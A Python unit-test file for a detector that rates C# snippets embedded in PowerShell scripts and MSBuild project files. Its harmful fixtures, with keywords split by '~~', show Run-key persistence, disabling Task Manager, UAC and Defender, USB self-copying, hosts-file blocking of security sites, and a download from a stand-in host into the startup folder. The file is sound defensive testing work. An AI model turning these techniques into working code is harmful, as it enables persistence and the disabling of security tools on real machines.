# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Changes of Windows made by C# code that a PowerShell script or a build file compiles while it runs (apicalls.py). Inert text that is
only rated, never compiled; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
from tests.test_start_up_ways import rate
import apicalls as A

CV = r'Software\Micro~~soft\Win~~dows\Current~~Version'
UP = r'Microsoft\Windows\Start Menu\Programs\Start~~up'


def ps(body, extra=''):
    return 'Add-~~Type -TypeDefinition @"\nusing System;\nusing System.IO;\nusing Micro~~soft.Win32;\npublic class Tool {\n  public static void Go() {\n    ' + body.replace('\n', '\n    ') + '\n  }\n' + extra + '}\n"@\n[Tool]::Go()\n'


def task(body):
    return ('<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">\n<Target Name="A"><T /></Target>\n<UsingTask TaskName="T" TaskFactory="CodeTaskFactory" AssemblyFile="C:\\x\\Microsoft.Build.Tasks.v4.0.dll">\n'
            '<Task><Code Type="Class" Language="cs"><![CDATA[\nusing System;\nusing Micro~~soft.Win32;\npublic class T : Task { public override bool Execute() {\n' + body + '\nreturn true; } }\n]]></Code></Task></UsingTask></Project>')


RUN = 'RegistryKey k = Registry.CurrentUser.OpenSub~~Key(@"' + CV + r'\Ru~~n", true);' + '\nk.Set~~Value("Update", %s);\nk.Close();'
BAD = {
    'start with Windows out of temp': ('ps1', ps(RUN % 'Path.Combine(Path.GetTempPath(), "svc.exe")')),
    'start with Windows out of appdata, folder in a name': ('ps1', ps('string p = Environment.GetFolder~~Path(Environment.SpecialFolder.ApplicationData) + "\\\\svc.exe";\n' + RUN % 'p')),
    'start with Windows out of temp (build file)': ('csproj', task(RUN % 'Path.Combine(Path.GetTempPath(), "svc.exe")')),
    'task manager': ('ps1', ps('var k = Registry.CurrentUser.CreateSub~~Key("' + CV.replace('\\', '\\\\') + r'\\Poli~~cies\\System");' + '\nk.Set~~Value("DisableTask~~Mgr", 1, RegistryValueKind.DWord);')),
    'administrator prompt off': ('ps1', ps('Registry.Set~~Value(@"HKEY_LOCAL_MACHINE\\' + CV + r'\Poli~~cies\System", "Enable~~LUA", 0);')),
    'defender off': ('ps1', ps('using (var k = Registry.LocalMachine.CreateSub~~Key(@"SOFT~~WARE\\Poli~~cies\\Micro~~soft\\Windows Defen~~der"))\n{\n  k.Set~~Value("DisableAnti~~Spyware", 1);\n}')),
    'copies itself to the start-up folder': ('ps1', ps('string me = System.Reflection.Assembly.GetExecutingAssembly().Location;\nFile.Co~~py(me, Path.Combine(Environment.GetFolder~~Path(Environment.SpecialFolder.Start~~up), "svc.exe"), true);')),
    'written into the start-up folder': ('ps1', ps('File.WriteAll~~Bytes(Environment.GetFolder~~Path(Environment.SpecialFolder.Start~~up) + @"\\svc.exe", data);')),
    'downloaded into the start-up folder': ('ps1', ps('new System.Net.Web~~Client().Download~~File("https://collect.example.invalid/a.exe", Environment.GetEnvironmentVariable("APPDATA") + @"\\' + UP + '\\a.exe");')),
    'copies itself to USB': ('ps1', ps('foreach (DriveInfo d in DriveInfo.GetDrives())\n  if (d.DriveType == DriveType.Remo~~vable)\n    File.Co~~py(System.Reflection.Assembly.GetExecutingAssembly().Location, d.Name + "photos.exe");')),
    'security sites out of reach': ('ps1', ps('File.AppendAll~~Text(@"C:\\Windows\\System32\\drivers\\etc\\ho~~sts", "\\n127.0.0.1 www.virus~~total.com\\n127.0.0.1 malware~~bytes.com");')),
    'stops the antivirus service': ('ps1', ps('var s = new System.ServiceProcess.ServiceController("Win~~Defend");\ns.St~~op();')),
}
OK = {
    'own setting': ('ps1', ps('RegistryKey k = Registry.CurrentUser.CreateSubKey(@"Software\\MyApp");\nk.SetValue("Theme", "dark");')),
    'installed program starts with Windows': ('ps1', ps('RegistryKey k = Registry.CurrentUser.OpenSubKey(@"' + CV + r'\Run", true);' + '\nk.SetValue("MyApp", @"C:\\Program Files\\MyApp\\MyApp.exe");')),
    'reads what starts': ('ps1', ps('RegistryKey k = Registry.CurrentUser.OpenSubKey(@"' + CV + r'\Run");' + '\nforeach (string n in k.GetValueNames()) Console.WriteLine(n + Path.GetTempPath() + "a.exe");')),
    'copies a file': ('ps1', ps('File.Copy("a.txt", @"D:\\backup\\a.txt", true);')),
    'own service': ('ps1', ps('var s = new System.ServiceProcess.ServiceController("MyApp");\ns.Stop();\ns.Start();')),
    'window at the top': ('ps1', ps('Set("a");', '  [DllImport("user32.dll")] public static extern bool SetForegroundWindow(IntPtr h);\n')),
}


class InsideAScript(unittest.TestCase):
    def test_harmful_changes_are_found(self):
        for name, (ext, text) in BAD.items():
            with self.subTest(name):
                self.assertNotEqual(rate(ext, text)['level'], 'low')

    def test_everyday_code_stays_low(self):
        for name, (ext, text) in OK.items():
            with self.subTest(name):
                r = rate(ext, text)
                self.assertEqual(r['level'], 'low', r['reasons'])

    def test_as_a_command(self):
        for code, want in (('Registry.CurrentUser.OpenSubKey(@"Software\\A", true).SetValue("B", Path.GetTempPath() + "c.exe");', 'reg add "hkcu\\Software\\A" /v B /d %temp%\\c.exe'),
                           ('RegistryKey.OpenBaseKey(RegistryHive.LocalMachine, RegistryView.Registry64).CreateSubKey("Software\\\\A").SetValue("B", 1);', 'reg add "hklm\\Software\\A" /v B /d 1')):
            with self.subTest(code):
                self.assertEqual(A.commands('cs', code), [want])

    def test_hostile_texts_take_no_time(self):
        for text in ('registry.currentuser ' * 40000 + 'subkey setvalue(', 'registry.currentuser.opensubkey("a").setvalue("b", c);' * 20000, 'new servicecontroller("a");' * 20000 + '.stop(', 'file.copy(' * 100000,
                     'getfolderpath(' * 100000 + 'startup', 'startup file.create(' + '"' * 300000):
            with self.subTest(text[:30]):
                a = time.perf_counter()
                A.commands('cs', text)
                self.assertLess(time.perf_counter() - a, 5)


if __name__ == '__main__':
    unittest.main()
